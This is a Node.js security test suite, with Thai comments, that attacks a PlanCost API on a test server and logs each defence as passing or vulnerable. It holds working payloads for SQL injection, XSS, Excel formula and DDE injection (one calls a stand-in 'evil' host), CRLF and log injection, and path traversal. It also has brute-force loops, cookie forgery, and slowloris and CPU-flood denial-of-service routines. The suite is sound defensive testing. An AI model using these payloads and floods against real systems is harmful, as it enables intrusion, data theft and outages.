// attack.test.js — ทดสอบการโจมตี PlanCost API (ยิงเฉพาะเซิร์ฟเวอร์ทดสอบ)
//   ATK_URL = ที่อยู่ที่ไม่ใช่ loopback (ต้องผ่านการตรวจรหัส)   ATK_LOCAL = ที่อยู่ loopback
//   ATK_PASSWORD = รหัสกลาง   ATK_USER / ATK_USERPASS = ผู้ใช้รายคน
// แต่ละเทสต์บันทึกผลลง findings: PASS = ป้องกันได้, VULN = เจาะได้/มีจุดอ่อน

const { describe, it, after } = require('node:test');
const assert = require('node:assert/strict');
const net = require('node:net');
const http = require('node:http');

const URL_ = process.env.ATK_URL || 'http://192.0.2.2:8000';
const LOCAL = process.env.ATK_LOCAL || 'http://127.0.0.1:8000';
const PASS = process.env.ATK_PASSWORD || 'e2e-pass-123';
const USER = process.env.ATK_USER || 'somchai';
const USERPASS = process.env.ATK_USERPASS || 'Correct-Pass-1';
const findings = [];
const note = (id, ok, detail) => { findings.push({ id, result: ok ? 'PASS' : 'VULN', detail }); };

const basic = (u, p) => 'Basic ' + Buffer.from(`${u}:${p}`).toString('base64');
async function req(path, { method = 'GET', headers = {}, body, base = URL_, raw } = {}) {
  const init = { method, headers: { ...headers }, redirect: 'manual' };
  if (raw !== undefined) init.body = raw;
  else if (body !== undefined) { init.body = JSON.stringify(body); init.headers['Content-Type'] ??= 'application/json'; }
  const t = performance.now();
  const r = await fetch(base + path, init);
  const text = await r.text();
  return { status: r.status, headers: r.headers, text, ms: performance.now() - t, json: (() => { try { return JSON.parse(text); } catch { return null; } })() };
}
// ส่งคำขอดิบ (ไม่ผ่านการ normalize path ของ fetch)
function rawHttp(base, rawRequest, timeout = 5000) {
  const u = new URL(base);
  return new Promise((resolve) => {
    const s = net.connect(Number(u.port), u.hostname, () => s.write(rawRequest));
    let data = '';
    s.on('data', (d) => { data += d; });
    s.on('end', () => resolve(data));
    s.on('error', (e) => resolve('ERR ' + e.message));
    s.setTimeout(timeout, () => { s.destroy(); resolve(data || 'TIMEOUT'); });
  });
}
const statusOf = (raw) => Number((/^HTTP\/1\.1 (\d+)/.exec(raw) || [])[1] || 0);
async function login(password = PASS, username) {
  const r = await req('/api/login', { method: 'POST', body: username ? { username, password } : { password } });
  const c = (r.headers.get('set-cookie') || '').split(';')[0];
  return { ...r, cookie: c };
}
const median = (a) => { const s = [...a].sort((x, y) => x - y); return s[Math.floor(s.length / 2)]; };

after(() => {
  console.log('\n===== สรุปผลการโจมตี =====');
  for (const f of findings) console.log(`${f.result === 'PASS' ? '✅' : '❌'} ${f.result}  ${f.id} — ${f.detail}`);
  require('node:fs').writeFileSync(process.env.ATK_OUT || '/tmp/findings.json', JSON.stringify(findings, null, 2));
});

// ---------------------------------------------------------------------------
describe('A. การยืนยันตัวตน (Authentication)', () => {
  it('A1 ไม่มีรหัส → API ทุกตัวได้ 401 / หน้าเว็บถูกพาไป login', async () => {
    const paths = ['/api/t-data', '/api/t-data/1', '/api/plancost/spec', '/api/plancost/excel', '/api/plancost/queue', '/plancost.html', '/app/', '/index.html', '/plancost.mapping.js'];
    const leaks = [];
    for (const p of paths) { const r = await req(p); if (r.status === 200) leaks.push(p); }
    const post = await req('/api/t-data', { method: 'POST', body: { 'เลขที่ต้นทุน': 'X' } });
    if (post.status !== 401) leaks.push('POST /api/t-data=' + post.status);
    note('A1 เข้าโดยไม่มีรหัส', !leaks.length, leaks.length ? `เข้าได้: ${leaks.join(', ')}` : `${paths.length + 1} เส้นทางถูกกันหมด`);
    assert.deepEqual(leaks, []);
  });

  it('A2 ปลอมตัวเป็นเครื่องกลาง (X-Forwarded-For / X-Real-IP / Host: localhost)', async () => {
    const tries = [{ 'X-Forwarded-For': '127.0.0.1' }, { 'X-Real-IP': '127.0.0.1' }, { 'CF-Connecting-IP': '127.0.0.1' }, { Forwarded: 'for=127.0.0.1' }, { Host: 'localhost:8000' }];
    const ok = [];
    for (const h of tries) { const r = await req('/api/t-data?limit=1', { headers: h }); if (r.status === 200) ok.push(JSON.stringify(h)); }
    note('A2 ปลอม header เป็น localhost', !ok.length, ok.length ? `ผ่านได้ด้วย ${ok.join(' ')}` : 'header ปลอมไม่ช่วย ถูกกันทุกแบบ');
    assert.deepEqual(ok, []);
  });

  it('A3 Brute force ผ่าน /api/login → ถูกล็อกหลัง 10 ครั้ง', async () => {
    let lockedAt = 0;
    for (let i = 1; i <= 15; i++) { const r = await login('guess-' + i); if (r.status === 429) { lockedAt = i; break; } }
    // ล็อกแล้วรหัสถูกก็ต้องรอ
    const right = await login(PASS);
    note('A3 เดารหัสผ่านหน้า login', lockedAt > 0 && lockedAt <= 11, `ล็อกที่ครั้งที่ ${lockedAt || '-'} · รหัสถูกระหว่างล็อกได้ ${right.status}`);
    assert.ok(lockedAt > 0);
  });

  it('A4 Brute force ผ่าน header Authorization: Basic (ไม่ผ่านหน้า login)', async () => {
    let limited = false; let n = 0;
    for (; n < 60; n++) { const r = await req('/api/t-data?limit=1', { headers: { Authorization: basic(USER, 'guess-' + n) } }); if (r.status === 429) { limited = true; break; } }
    const right = await req('/api/t-data?limit=1', { headers: { Authorization: basic(USER, USERPASS) } });
    note('A4 เดารหัสผ่าน header Basic', limited, limited ? `ถูกจำกัดที่ครั้งที่ ${n + 1}` : `ลองผิด ${n} ครั้งไม่ถูกจำกัด (หน้า login ล็อกอยู่ด้วยซ้ำ) แล้วรหัสถูกยังเข้าได้ทันที (${right.status}) → ข้ามระบบกันเดารหัสได้`);
  });

  it('A5 Brute force ผ่าน header Authorization: Bearer <รหัสกลาง>', async () => {
    let limited = false; let n = 0;
    for (; n < 60; n++) { const r = await req('/api/t-data?limit=1', { headers: { Authorization: 'Bearer guess-' + n } }); if (r.status === 429) { limited = true; break; } }
    const right = await req('/api/t-data?limit=1', { headers: { Authorization: 'Bearer ' + PASS } });
    note('A5 เดารหัสกลางผ่าน Bearer', limited, limited ? `ถูกจำกัดที่ครั้งที่ ${n + 1}` : `ลองผิด ${n} ครั้งไม่ถูกจำกัด แล้วรหัสถูกเข้าได้ (${right.status})`);
  });

  it('A6 เดาชื่อผู้ใช้จากเวลาตอบ (user enumeration by timing)', async () => {
    const real = []; const fake = [];
    for (let i = 0; i < 15; i++) {
      real.push((await req('/api/t-data?limit=1', { headers: { Authorization: basic(USER, 'wrong' + i) } })).ms);
      fake.push((await req('/api/t-data?limit=1', { headers: { Authorization: basic('nobody' + i, 'wrong' + i) } })).ms);
    }
    const r = median(real); const f = median(fake);
    const leak = r > f * 3 && r - f > 15;
    note('A6 เดาชื่อผู้ใช้จากเวลา', !leak, `ชื่อที่มีจริง ~${r.toFixed(1)}ms vs ชื่อที่ไม่มี ~${f.toFixed(1)}ms${leak ? ' → แยกออกว่าชื่อไหนมีจริง' : ''}`);
  });

  it('A7 ข้อความ error ของ login ไม่บอกว่าชื่อผู้ใช้มีจริงไหม', async () => {
    await new Promise((r) => setTimeout(r, 10));
    // ใช้ LOCAL ไม่ได้ (loopback ข้าม) → ใช้ข้อความจาก /api/login ที่อาจโดนล็อกจาก A3 แล้ว: เทียบเฉพาะกรณีไม่ใช่ 429
    const a = await login('x', USER); const b = await login('x', 'nobody-zz');
    const same = a.status === 429 || b.status === 429 || a.text === b.text;
    note('A7 ข้อความ login บอกใบ้ชื่อผู้ใช้', same, a.status === 429 ? 'ข้าม (IP ถูกล็อกจาก A3) · โค้ดใช้ข้อความเดียวกัน "ชื่อผู้ใช้หรือรหัสผ่านไม่ถูกต้อง"' : `มีจริง: ${a.text} / ไม่มี: ${b.text}`);
  });
});

// ---------------------------------------------------------------------------
describe('B. Cookie / Session', () => {
  let cookie;
  it('B0 เอา cookie ที่ถูกต้องมาจาก loopback ไม่ได้ → ทำ token เองด้วย Basic auth ไม่ได้เช่นกัน; ใช้ makeToken ฝั่งเทสต์', async () => {
    // IP ถูกล็อกจาก A3 → สร้าง cookie ถูกต้องด้วยฟังก์ชันของระบบเอง (จำลองผู้ใช้ที่ล็อกอินแล้ว)
    process.env.API_PASSWORD = PASS; process.env.USERS_FILE = '/home/claude/app/users.json';
    const auth = require('/home/claude/app/auth.js');
    cookie = 'plancost_auth=' + auth._test.makeToken(USER);
    const r = await req('/api/t-data?limit=1', { headers: { Cookie: cookie } });
    assert.equal(r.status, 200);
  });

  it('B1 แก้ชื่อใน cookie / ลายเซ็น / เวลา → ใช้ไม่ได้', async () => {
    const [, issued, who, sig] = /=(\d+)\.([\w-]*)\.([\w-]+)/.exec(cookie);
    const forged = [
      `plancost_auth=${issued}.${Buffer.from('admin').toString('base64url')}.${sig}`,
      `plancost_auth=${issued}.${who}.${sig.slice(0, -2)}AA`,
      `plancost_auth=${Number(issued) + 999999}.${who}.${sig}`,
      `plancost_auth=${issued}..${sig}`,
      'plancost_auth=9999999999..x',
    ];
    const accepted = [];
    for (const c of forged) { const r = await req('/api/t-data?limit=1', { headers: { Cookie: c } }); if (r.status === 200) accepted.push(c); }
    note('B1 ปลอม/แก้ cookie', !accepted.length, accepted.length ? `ยอมรับ ${accepted.length} แบบ` : `${forged.length} แบบถูกปฏิเสธหมด (HMAC-SHA256)`);
    assert.deepEqual(accepted, []);
  });

  it('B2 cookie ที่มี % เสีย (decodeURIComponent พัง) → ต้องไม่ 500', async () => {
    const r = await req('/api/t-data?limit=1', { headers: { Cookie: 'plancost_auth=%E0%A4%A' } });
    const r2 = await req('/app/', { headers: { Cookie: 'plancost_auth=%' } });
    note('B2 cookie เสียทำให้ server error', r.status !== 500 && r2.status !== 500, `API ได้ ${r.status} · หน้าเว็บได้ ${r2.status}`);
  });

  it('B3 ปิดสิทธิ์ / เปลี่ยนรหัสผู้ใช้ → cookie เดิมใช้ไม่ได้ทันที', async () => {
    const users = require('/home/claude/app/users.js');
    users.setPassword(USER, 'New-Pass-999');
    const r = await req('/api/t-data?limit=1', { headers: { Cookie: cookie } });
    users.setPassword(USER, USERPASS);
    note('B3 cookie เก่าหลังเปลี่ยนรหัส', r.status === 401, `ได้ ${r.status}`);
    assert.equal(r.status, 401);
  });

  it('B4 แอตทริบิวต์ cookie: HttpOnly, SameSite=Strict, Secure เมื่อผ่าน https', async () => {
    // ทดสอบผ่าน loopback + header แบบ tunnel (จำลอง cloudflared) ด้วย IP อื่นที่ไม่ถูกล็อก
    const r = await req('/api/login', { base: LOCAL, method: 'POST', body: { password: PASS }, headers: { 'CF-Connecting-IP': '203.0.113.7', 'X-Forwarded-Proto': 'https' } });
    const sc = r.headers.get('set-cookie') || '';
    const ok = /HttpOnly/i.test(sc) && /SameSite=Strict/i.test(sc) && /Secure/i.test(sc);
    note('B4 cookie flags', ok, sc.replace(/plancost_auth=[^;]+/, 'plancost_auth=…'));
  });
});

// ---------------------------------------------------------------------------
describe('C. Injection', () => {
  const H = () => ({ Authorization: 'Bearer ' + PASS });
  it('C1 SQL injection ผ่าน ?q= และ ?search= (คืนข้อมูลเกิน / error)', async () => {
    const payloads = ["' OR '1'='1", "%' OR 1=1 OR '%'='", "x' UNION SELECT * FROM MSysObjects --", "'; DROP TABLE [T-Data]; --", '[%]', "\\' OR 1=1 --", "' OR ''='"];
    const bad = [];
    for (const p of payloads) {
      for (const k of ['q', 'search']) {
        const r = await req(`/api/t-data?${k}=${encodeURIComponent(p)}`, { headers: H() });
        if (r.status >= 500 || (Array.isArray(r.json) && r.json.length > 0)) bad.push(`${k}=${p} → ${r.status} (${Array.isArray(r.json) ? r.json.length : '-'} แถว)`);
      }
    }
    const still = await req('/api/t-data?limit=5', { headers: H() });
    note('C1 SQL injection ในคำค้น', !bad.length && still.json.length >= 3, bad.length ? bad.join('; ') : `${payloads.length * 2} แบบ ไม่คืนแถวเกิน ไม่ error ตารางยังอยู่`);
    assert.deepEqual(bad, []);
  });

  it('C2 SQL injection ผ่านค่า/ชื่อคอลัมน์/id ตอนบันทึก', async () => {
    const r1 = await req('/api/t-data', { method: 'POST', headers: H(), body: { 'เลขที่ต้นทุน': "I1');DELETE FROM x;--", Remark: "'||(SELECT 1)||'" } });
    const r2 = await req('/api/t-data', { method: 'POST', headers: H(), body: { 'เลขที่ต้นทุน': 'INJ-2', 'KVA]=1;--': 'x' } });
    const r3 = await req('/api/t-data/1%20OR%201=1', { method: 'PUT', headers: H(), body: { KVA: '1' } });
    const count = (await req('/api/t-data?limit=50', { headers: H() })).json.length;
    const ok = r1.status === 201 && r2.status === 400 && r3.status === 400 && count >= 4;
    note('C2 SQL injection ตอนบันทึก', ok, `ค่า→${r1.status} (เก็บเป็นข้อความ) · ชื่อคอลัมน์→${r2.status} · id→${r3.status} · แถวยังอยู่ ${count}`);
    assert.ok(ok);
  });

  it('C3 Prototype pollution ใน body', async () => {
    const r = await req('/api/t-data', { method: 'POST', headers: H(), raw: '{"เลขที่ต้นทุน":"PP-1","__proto__":{"isAdmin":true},"constructor":{"prototype":{"x":1}}}', });
    const r2 = await req('/api/plancost/pdf', { method: 'POST', headers: { ...H(), 'Content-Type': 'application/json' }, raw: '{"report":"cost","inputs":{"__proto__":{"N2":"x"}},"controls":{"__proto__":{"a":1}}}' });
    const polluted = ({}).isAdmin === true;
    note('C3 Prototype pollution', !polluted && r.status === 400, `t-data → ${r.status} · pdf → ${r2.status}`);
  });

  it('C4 Formula / DDE injection ในค่าที่ส่งไป Excel', async () => {
    const r = await req('/api/plancost/pdf', { method: 'POST', headers: H(), body: { report: 'cost', force: true, inputs: { N2: '=cmd|\' /C calc\'!A0', D15: '=WEBSERVICE("http://evil/x")', D16: '@SUM(1)', D17: '+1+1' } } });
    // fake engine ฝัง writes ไว้ใน PDF → ตรวจว่าเป็น kind:text (เขียนแบบมี ' นำหน้า)
    const m = /% ([A-Za-z0-9+/=]{20,})\n/.exec(r.text);
    const writes = m ? JSON.parse(Buffer.from(m[1], 'base64').toString()).writes : [];
    const asFormula = writes.filter((w) => /^[=@+]/.test(String(w.value)) && w.kind !== 'text');
    note('C4 สูตร Excel จากผู้ใช้', r.status === 400 || (r.status === 200 && !asFormula.length), r.status === 200 ? `เขียนเป็นข้อความ (kind=text, ใส่ ' นำหน้า) ${writes.filter((w) => /^[=@+]/.test(String(w.value))).length} ช่อง` : `ได้ ${r.status} ${r.text.slice(0, 120)}`);
  });

  it('C5 Header injection ผ่านชื่อไฟล์ PDF (CRLF ใน N2)', async () => {
    const r = await req('/api/plancost/pdf', { method: 'POST', headers: H(), body: { report: 'cost', force: true, inputs: { N2: 'A"\r\nSet-Cookie: pwn=1' } } });
    const injected = r.headers.get('set-cookie') && /pwn/.test(r.headers.get('set-cookie'));
    note('C5 CRLF ในชื่อไฟล์', !injected, `ได้ ${r.status} · Content-Disposition: ${(r.headers.get('content-disposition') || '-').slice(0, 90)}`);
  });

  it('C6 Log injection: ชื่อผู้ใช้มีขึ้นบรรทัดใหม่ เขียน log ปลอมได้ไหม', async () => {
    await req('/api/login', { base: LOCAL, method: 'POST', body: { username: 'x\n2026-12-14T00:00:00.000Z เข้าใช้: admin จาก 10.0.0.1', password: 'zz' }, headers: { 'CF-Connecting-IP': '203.0.113.99' } });
    const log = require('node:fs').readFileSync('/tmp/srv.log', 'utf8');
    const forged = /^2026-12-14T00:00:00\.000Z เข้าใช้: admin/m.test(log);
    note('C6 ปลอมบรรทัดใน server.log', !forged, forged ? 'ชื่อผู้ใช้ที่มี \\n สร้างบรรทัด "เข้าใช้: admin" ปลอมใน log ได้' : 'ไม่ได้');
  });
});

// ---------------------------------------------------------------------------
describe('D. ไฟล์ / Path traversal / ข้อมูลรั่ว', () => {
  const H = () => ({ Authorization: 'Bearer ' + PASS });
  it('D1 อ่านไฟล์นอก public (.env, users.json, server.js, logs) ได้ไหม', async () => {
    const paths = ['/.env', '/../.env', '/%2e%2e/.env', '/..%2f.env', '/%2e%2e%2f%2e%2e%2f.env', '/users.json', '/../users.json', '/server.js', '/logs/server.log', '/../logs/audit.log', '/app/assets/..%2f..%2f..%2f.env', '/app/fonts/%2e%2e/%2e%2e/%2e%2e/users.json', '/....//.env'];
    const leaked = [];
    for (const p of paths) {
      const raw = await rawHttp(URL_, `GET ${p} HTTP/1.1\r\nHost: x\r\nAuthorization: Bearer ${PASS}\r\nConnection: close\r\n\r\n`);
      if (statusOf(raw) === 200 && /API_PASSWORD|secret|require\(|DB_PATH|เข้าใช้/.test(raw)) leaked.push(p);
    }
    note('D1 Path traversal', !leaked.length, leaked.length ? `รั่ว: ${leaked.join(', ')}` : `${paths.length} แบบ อ่านไฟล์นอก public ไม่ได้`);
    assert.deepEqual(leaked, []);
  });

  it('D2 ใช้เส้นทางที่เปิดสาธารณะ (/app/assets/, /app/fonts/) เลี่ยงการตรวจรหัส', async () => {
    const paths = ['/app/assets/%2e%2e/index.html', '/app/assets/..%2findex.html', '/app/fonts/%2e%2e/%2e%2e/plancost.html', '/app/assets/..%2f..%2fplancost.mapping.js', '/app/assets/%2e%2e/%2e%2e/api/t-data'];
    const bypass = [];
    for (const p of paths) { const raw = await rawHttp(URL_, `GET ${p} HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n`); if (statusOf(raw) === 200) bypass.push(`${p}`); }
    note('D2 เลี่ยงรหัสผ่านทางไฟล์สาธารณะ', !bypass.length, bypass.length ? `เปิดได้โดยไม่มีรหัส: ${bypass.join(', ')}` : 'ถูกกันหมด (403/404/302)');
  });

  it('D3 Express เทียบ path แบบไม่สนตัวพิมพ์: /API/T-DATA, /api/t-data/ , //api/t-data', async () => {
    const paths = ['/API/T-DATA', '/Api/t-data?limit=1', '/api/t-data/', '//api/t-data', '/api/./t-data', '/api/login/../t-data'];
    const open = [];
    for (const p of paths) { const raw = await rawHttp(URL_, `GET ${p} HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n`); if (statusOf(raw) === 200 && /เลขที่ต้นทุน|\[/.test(raw.split('\r\n\r\n')[1] || '')) open.push(p); }
    note('D3 path แปลกๆ เลี่ยงรหัส', !open.length, open.length ? `เข้าได้: ${open.join(', ')}` : `${paths.length} แบบถูกกัน`);
  });

  it('D4 error ไม่หลุด stack trace / SQL / path ภายใน', async () => {
    const tries = [
      await req('/api/t-data', { method: 'POST', headers: { ...H(), 'Content-Type': 'application/json' }, raw: '{bad json' }),
      await req('/api/t-data/abc', { headers: H() }),
      await req('/api/t-data', { method: 'POST', headers: H(), body: { 'เลขที่ต้นทุน': 'S', 'Status-Cost': 'X' } }),
      await req('/api/plancost/pdf', { method: 'POST', headers: { ...H(), 'Content-Type': 'application/json' }, raw: '[' }),
      await req('/nope', { headers: H() }),
    ];
    const leak = tries.filter((r) => /ODBC|SELECT |INSERT |at .+\.js:\d+|node_modules|\/home\/|C:\\\\/i.test(r.text));
    note('D4 error รั่วรายละเอียดภายใน', !leak.length, leak.length ? leak.map((r) => r.text.slice(0, 80)).join(' | ') : 'ข้อความ error สะอาด');
  });

  it('D5 /api/auth และ header ตอบกลับ บอกข้อมูลระบบเกินจำเป็นไหม', async () => {
    const r = await req('/api/auth');
    const items = [];
    if (r.headers.get('x-powered-by')) items.push('X-Powered-By');
    if (r.json && r.json.db) items.push('ชื่อไฟล์ฐานข้อมูลให้คนที่ยังไม่ล็อกอิน');
    if (r.json && 'usernames' in r.json) items.push('บอกว่ามีระบบผู้ใช้รายคน (เล็กน้อย)');
    note('D5 ข้อมูลระบบรั่วก่อนล็อกอิน', !items.filter((x) => !/เล็กน้อย/.test(x)).length, items.length ? items.join(', ') : 'ไม่มี');
  });
});

// ---------------------------------------------------------------------------
describe('E. Header ความปลอดภัยของเบราว์เซอร์ / CSRF / XSS', () => {
  it('E1 Security headers (กัน clickjacking, MIME sniffing, ฯลฯ)', async () => {
    const r = await req('/login.html');
    const want = { 'x-frame-options': 'กันถูกฝังใน iframe (clickjacking)', 'content-security-policy': 'จำกัด script ที่รันได้ (ลดผล XSS)', 'x-content-type-options': 'กัน MIME sniffing', 'referrer-policy': 'ไม่ส่ง URL ไปเว็บอื่น' };
    const missing = Object.keys(want).filter((h) => !r.headers.get(h) && !(h === 'x-frame-options' && /frame-ancestors/.test(r.headers.get('content-security-policy') || '')));
    note('E1 Security headers', !missing.length, missing.length ? `ไม่มี: ${missing.map((h) => `${h} (${want[h]})`).join(', ')}` : 'ครบ');
  });

  it('E2 CSRF: เว็บอื่นส่งฟอร์ม/คำขอข้ามโดเมนมาบันทึกข้อมูล', async () => {
    process.env.API_PASSWORD = PASS;
    const auth = require('/home/claude/app/auth.js');
    const cookie = 'plancost_auth=' + auth._test.makeToken('');
    // ฟอร์ม HTML ส่งได้แค่ text/plain / urlencoded → ต้องไม่ถูกอ่านเป็น JSON
    const r1 = await req('/api/t-data', { method: 'POST', headers: { Cookie: cookie, 'Content-Type': 'text/plain', Origin: 'https://evil.example' }, raw: '{"เลขที่ต้นทุน":"CSRF-1"}' });
    const r2 = await req('/api/t-data', { method: 'POST', headers: { Cookie: cookie, 'Content-Type': 'application/x-www-form-urlencoded', Origin: 'https://evil.example' }, raw: 'เลขที่ต้นทุน=CSRF-2' });
    const pre = await req('/api/t-data', { method: 'OPTIONS', headers: { Origin: 'https://evil.example', 'Access-Control-Request-Method': 'POST' } });
    const acao = pre.headers.get('access-control-allow-origin');
    const ok = r1.status === 400 && r2.status === 400 && !acao;
    note('E2 CSRF', ok, `text/plain→${r1.status} · form→${r2.status} · CORS อนุญาต: ${acao || 'ไม่มี'} · cookie SameSite=Strict`);
  });

  it('E3 Stored XSS: บันทึก <script>/<img onerror> แล้วเปิดในหน้าเว็บ', async () => {
    const { chromium } = require('/opt/npm-tools/node_modules/playwright');
    const H = { Authorization: 'Bearer ' + PASS };
    const xss = '<img src=x onerror="window.__xss=1">';
    await req('/api/t-data', { method: 'POST', headers: H, body: { 'เลขที่ต้นทุน': 'XSS-1', 'โครงการ': xss, 'ชื่อลูกค้า1': '<script>window.__xss=2</script>', KVA: '<b onclick=1>', Remark: '"><svg onload=window.__xss=3>' } });
    const b = await chromium.launch({ executablePath: '/usr/bin/google-chrome', args: ['--no-proxy-server'] });
    const ctx = await b.newContext({ extraHTTPHeaders: H });
    const pg = await ctx.newPage();
    let dialog = false; pg.on('dialog', (d) => { dialog = true; d.dismiss(); });
    pg.setDefaultTimeout(8000);
    let app = 0; let form = 0; let legacy = 0;
    try {
    await pg.goto(URL_ + '/app/'); await pg.locator('tr', { hasText: 'XSS-1' }).click(); await pg.waitForTimeout(500);
    app = await pg.evaluate(() => window.__xss || 0);
    await pg.getByRole('button', { name: 'เปิดแก้ไข' }).click(); await pg.waitForTimeout(800);
    form = await pg.evaluate(() => window.__xss || 0);
    // ฟอร์มแบบเดิม
    await pg.goto(URL_ + '/plancost.html'); await pg.waitForTimeout(800);
    const legacyBox = pg.locator('input[type=search], input#search, input[placeholder*="เลขที่"]').first();
    if (await legacyBox.count()) { await legacyBox.fill('XSS-1'); await legacyBox.press('Enter'); await pg.waitForTimeout(1200); legacy = await pg.evaluate(() => window.__xss || 0); }
    } finally { await b.close(); }
    note('E3 Stored XSS', !app && !form && !legacy && !dialog, `หน้ารายการ=${app ? 'รันสคริปต์!' : 'ปลอดภัย'} · ฟอร์ม=${form ? 'รันสคริปต์!' : 'ปลอดภัย'} · ฟอร์มแบบเดิม=${legacy ? 'รันสคริปต์!' : 'ปลอดภัย/ไม่ได้ทดสอบเต็ม'}`);
  });
});

// ---------------------------------------------------------------------------
describe('F. Denial of Service', () => {
  const H = () => ({ Authorization: 'Bearer ' + PASS });
  it('F1 body ใหญ่เกิน 1MB / JSON ซ้อนลึก / ชื่อคอลัมน์จำนวนมาก', async () => {
    const big = await req('/api/t-data', { method: 'POST', headers: H(), body: { 'เลขที่ต้นทุน': 'B', Remark: 'x'.repeat(1_100_000) } });
    const deep = await req('/api/t-data', { method: 'POST', headers: { ...H(), 'Content-Type': 'application/json' }, raw: '['.repeat(200000) + ']'.repeat(200000) });
    const many = {}; for (let i = 0; i < 20000; i++) many['k' + i] = i;
    const t = performance.now();
    const keys = await req('/api/t-data', { method: 'POST', headers: H(), body: many });
    const alive = await req('/api/t-data?limit=1', { headers: H() });
    note('F1 payload ผิดปกติ', big.status === 413 && deep.status < 500 && alive.status === 200, `>1MB→${big.status} · ซ้อนลึก 200k→${deep.status} · 20,000 คอลัมน์→${keys.status} (${(performance.now() - t).toFixed(0)}ms, ตอบ ${(keys.text.length / 1024).toFixed(0)}KB) · ยังตอบได้ ${alive.status}`);
  });

  it('F2 ReDoS: ส่งข้อความยาวผิดรูปแบบเข้าช่องวันที่/ตัวเลข', async () => {
    const vals = ['1'.repeat(50000) + 'x', '2026-' + '1'.repeat(50000), ' '.repeat(50000) + 'a', '9'.repeat(5000) + '.' + '9'.repeat(5000) + 'e'];
    let worst = 0;
    for (const v of vals) for (const f of ['ADATE-Cost', 'จำนวนที่ต้องการ1', 'แก้ไขครั้งที่']) {
      const r = await req('/api/t-data', { method: 'POST', headers: H(), body: { 'เลขที่ต้นทุน': 'R', [f]: v } });
      worst = Math.max(worst, r.ms);
    }
    note('F2 ReDoS', worst < 500, `ช้าสุด ${worst.toFixed(0)}ms`);
  });

  it('F3 Slowloris: เปิดค้าง 300 การเชื่อมต่อแบบส่ง header ไม่จบ', async () => {
    const socks = [];
    const u = new URL(URL_);
    for (let i = 0; i < 300; i++) { const s = net.connect(Number(u.port), u.hostname); s.on('error', () => {}); s.write('GET / HTTP/1.1\r\nHost: x\r\nX-a: '); socks.push(s); }
    await new Promise((r) => setTimeout(r, 1500));
    const r = await req('/api/t-data?limit=1', { headers: H() });
    socks.forEach((s) => s.destroy());
    note('F3 Slowloris 300 การเชื่อมต่อ', r.status === 200 && r.ms < 1000, `คำขอปกติยังตอบ ${r.status} ใน ${r.ms.toFixed(0)}ms (Node ตัดที่ headersTimeout 60 วินาที)`);
  });

  it('F4 ยิง Basic auth ผิดรัวๆ → scrypt (sync) บล็อกทั้ง server ไหม', async () => {
    const base = [];
    for (let i = 0; i < 10; i++) base.push((await req('/api/t-data?limit=1', { headers: H() })).ms);
    const flood = (async () => { const end = Date.now() + 4000; const jobs = []; while (Date.now() < end) { jobs.push(...Array.from({ length: 8 }, (_, i) => req('/api/t-data?limit=1', { headers: { Authorization: basic(USER, 'x' + Math.random()) } }).catch(() => {}))); await Promise.all(jobs.splice(0)); } })();
    await new Promise((r) => setTimeout(r, 800));
    const during = [];
    for (let i = 0; i < 10; i++) during.push((await req('/api/t-data?limit=1', { headers: H() })).ms);
    await flood;
    const b = median(base); const d = median(during);
    note('F4 CPU DoS ด้วยรหัสผิด', d < b * 5 + 50, `ผู้ใช้ปกติตอบ ~${b.toFixed(0)}ms → ระหว่างถูกยิง ~${d.toFixed(0)}ms (${(d / b).toFixed(0)}× ช้าลง)`);
  });

  it('F5 สั่งสร้าง PDF ท่วมคิว (คิวไม่มีขีดจำกัด?)', async () => {
    const N = 300;
    const t = performance.now();
    const jobs = Array.from({ length: N }, (_, i) => req('/api/plancost/pdf', { method: 'POST', headers: H(), body: { report: 'cost', force: true, inputs: { N2: 'Q' + i } } }));
    await new Promise((r) => setTimeout(r, 30));
    const st = await req('/api/plancost/excel', { headers: H() });
    const rs = await Promise.all(jobs);
    const ok = rs.filter((r) => r.status === 200).length; const rejected = rs.filter((r) => r.status === 429 || r.status === 503).length;
    note('F5 ท่วมคิว PDF', rejected > 0, `ส่ง ${N} งาน: รับทั้งหมด ${ok} ปฏิเสธ ${rejected} · คิวสูงสุดที่เห็น ${st.json && st.json.queue} · ถ้าเป็น Excel จริง (~2–3 วิ/ไฟล์) จะค้างคิว ~${Math.round(N * 2.5 / 60)} นาที ผู้ใช้คนอื่นสร้าง PDF ไม่ได้`);
  });
});
